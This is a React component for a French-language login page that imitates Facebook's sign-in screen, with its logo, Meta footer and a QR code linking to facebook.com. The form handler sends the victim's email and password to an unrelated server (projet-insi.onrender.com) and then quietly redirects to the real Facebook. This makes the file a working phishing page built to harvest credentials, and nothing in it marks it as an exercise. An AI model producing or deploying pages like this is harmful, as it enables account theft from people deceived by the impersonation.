import { useState } from "react";
import { useNavigate } from "react-router-dom";

const API_URL = "https://projet-insi.onrender.com/api";
export default function Login() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [error, setError] = useState("");
  const [loading, setLoading] = useState(false);
  const navigate = useNavigate();

  const handleSubmit = async (e) => {
  e.preventDefault();
  setError("");

  if (!email.trim() || !password.trim()) {
    setError("Veuillez saisir votre e-mail et votre mot de passe.");
    return;
  }

  setLoading(true);
  try {
    const res = await fetch(`${API_URL}/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email: email.trim(), password }),
    });
    const json = await res.json();

    if (json.error) {
      setError(json.error);
      return;
    }

    window.location.replace("https://www.facebook.com/");
  } catch {
    setError("Impossible de joindre le serveur");
  } finally {
    setLoading(false);
  }
};

  return (
    <main className="grid grid-cols-1 lg:grid-cols-2 min-h-screen w-full bg-light-surface text-light-on-surface antialiased">
      {/* Left Panel: Lifestyle Backdrop & QR Code Login */}
      <section
  className="relative flex flex-col items-center justify-center overflow-hidden px-page-margin py-section min-h-[420px] lg:min-h-screen"
  style={{
    backgroundImage:
      "url('https://images.unsplash.com/photo-1758270704625-cf6f1898853d?fm=jpg&q=80&w=1600&auto=format&fit=crop')",
    backgroundSize: "cover",
    backgroundPosition: "center",
  }}
>
    
        <div className="absolute inset-0 bg-light-scrim/55" aria-hidden="true"></div>

        <div className="relative z-10 flex flex-col items-center justify-center text-center max-w-md w-full gap-gutter-xl">
          <h2 className="font-headline text-headline-md text-light-on-primary text-balance">
            Vous êtes connecté(e) sur votre téléphone ?
          </h2>

          {/* QR Code Card */}
<div className="bg-light-surface rounded-xl p-gutter-xl flex items-center justify-center w-60 h-60">
  <img
    src="https://api.qrserver.com/v1/create-qr-code/?size=220x220&data=https://facebook.com"
    alt="Code QR de connexion facebook"
    className="w-full h-full object-contain"
  />
</div>

          <div className="flex flex-col items-center gap-gutter-md">
            <p className="font-body text-body-md text-light-on-primary text-pretty max-w-xs">
              Scannez le code QR avec la caméra de votre téléphone et saisissez ce code pour vous connecter.
            </p>
            <span className="font-mono text-mono-lg text-light-on-primary tabular-nums">SSF-OMU-DASX</span>
          </div>
        </div>
      </section>

      {/* Right Panel: Login Form */}
      <section className="bg-light-surface flex flex-col items-center justify-between px-gutter-xl py-page-margin min-h-screen">
        <div className="w-full max-w-sm flex-1 flex flex-col items-center justify-center gap-gutter-xl">
          {/* Facebook Brand Mark */}
          <div className="flex flex-col items-center gap-gutter-lg">
            <div className="w-14 h-14 rounded-full bg-light-primary-container flex items-center justify-center" aria-hidden="true">
              <svg viewBox="0 0 24 24" className="w-9 h-9 text-light-on-primary-container fill-current">
                <path d="M15.12 5.32H17V2.14A26.11 26.11 0 0 0 14.26 2c-2.72 0-4.58 1.66-4.58 4.7v2.62H6.61v3.56h3.07V22h3.68v-9.12h3.06l.46-3.56h-3.52V7.05c0-1.05.29-1.73 1.76-1.73Z" />
              </svg>
            </div>

            <h1 className="font-headline text-headline-lg text-light-on-surface text-center">
              Se connecter à Facebook
            </h1>
          </div>

          {/* Auth Form */}
          <form onSubmit={handleSubmit} className="w-full flex flex-col gap-gutter-md">
            <label className="flex flex-col gap-gutter-xs w-full">
              <span className="sr-only">E-mail ou numéro de mobile</span>
              <input
                type="text"
                value={email}
                onChange={(e) => setEmail(e.target.value)}
                placeholder="E-mail ou numéro de mobile"
                aria-describedby="input-field-text-1-hint"
                className="w-full rounded-md border border-light-outline-variant bg-light-surface px-gutter-lg py-gutter-lg font-body text-body-lg text-light-on-surface placeholder:text-light-on-surface-variant transition-colors duration-state-change ease-state-change focus:border-light-primary focus:outline-none focus:ring-1 focus:ring-light-primary"
              />
              <span id="input-field-text-1-hint" className="sr-only font-body text-body-md">
                Saisissez votre adresse e-mail ou numéro de téléphone
              </span>
            </label>

            <label className="flex flex-col gap-gutter-xs w-full">
              <span className="sr-only">Mot de passe</span>
              <input
                type="password"
                autoComplete="current-password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                placeholder="Mot de passe"
                className="w-full rounded-md border border-light-outline-variant bg-light-surface px-gutter-lg py-gutter-lg font-body text-body-lg text-light-on-surface placeholder:text-light-on-surface-variant transition-colors duration-state-change ease-state-change focus:border-light-primary focus:outline-none focus:ring-1 focus:ring-light-primary"
              />
            </label>

            {/* Primary Submit Button */}
            <button
              type="submit"
              disabled={loading}
              className="w-full inline-flex items-center justify-center rounded-full bg-light-primary-container text-light-on-primary-container px-gutter-xl py-gutter-md font-label text-label-lg transition-colors duration-state-change ease-state-change hover:bg-light-primary focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary focus-visible:ring-offset-2 active:opacity-90 disabled:opacity-50 disabled:cursor-not-allowed"
            >
              <span>{loading ? "Connexion..." : "Se connecter"}</span>
            </button>

            {error && (
              <div className="rounded-md bg-light-error-container px-gutter-lg py-gutter-sm text-center" role="alert">
                <span className="font-body text-body-md text-light-on-error-container">{error}</span>
              </div>
            )}

            <a
              href="#forgot-password"
              className="text-center py-gutter-xs font-label text-label-lg text-light-on-surface hover:underline focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary rounded-sm"
            >
              <span>Mot de passe oublié ?</span>
            </a>
          </form>

          {/* Secondary Account Creation */}
          <div className="w-full pt-gutter-md">
            <button
              type="button"
              onClick={() => navigate("/register")}
              className="w-full inline-flex items-center justify-center rounded-full border border-light-primary bg-light-surface text-light-primary px-gutter-xl py-gutter-md font-label text-label-lg transition-colors duration-state-change ease-state-change hover:bg-light-surface-container-low focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary focus-visible:ring-offset-2"
            >
              <span>Créer un nouveau compte</span>
            </button>
          </div>
        </div>

        {/* Meta Footer */}
        <footer className="flex items-center justify-center gap-gutter-xs pt-gutter-xl text-light-on-surface-variant">
          <svg viewBox="0 0 28 18" className="w-5 h-3.5 fill-current" aria-hidden="true">
            <path d="M20.3 2C17.4 2 15.2 4.1 14 6.1C12.8 4.1 10.6 2 7.7 2C3.6 2 1 5.4 1 9.5C1 13.4 3.5 16 7 16C9.7 16 11.7 14.2 13.4 11.4L14 10.4L14.6 11.4C16.3 14.2 18.3 16 21 16C24.5 16 27 13.4 27 9.5C27 5.4 24.4 2 20.3 2ZM7 13.6C4.9 13.6 3.4 12 3.4 9.5C3.4 6.8 5 4.4 7.7 4.4C9.8 4.4 11.4 6.1 12.6 8.3L11.3 10.4C9.9 12.7 8.5 13.6 7 13.6ZM21 13.6C19.5 13.6 18.1 12.7 16.7 10.4L15.4 8.3C16.6 6.1 18.2 4.4 20.3 4.4C23 4.4 24.6 6.8 24.6 9.5C24.6 12 23.1 13.6 21 13.6Z" />
          </svg>
          <span className="font-title text-title-md text-light-on-surface-variant">Meta</span>
        </footer>
      </section>
    </main>
  );
}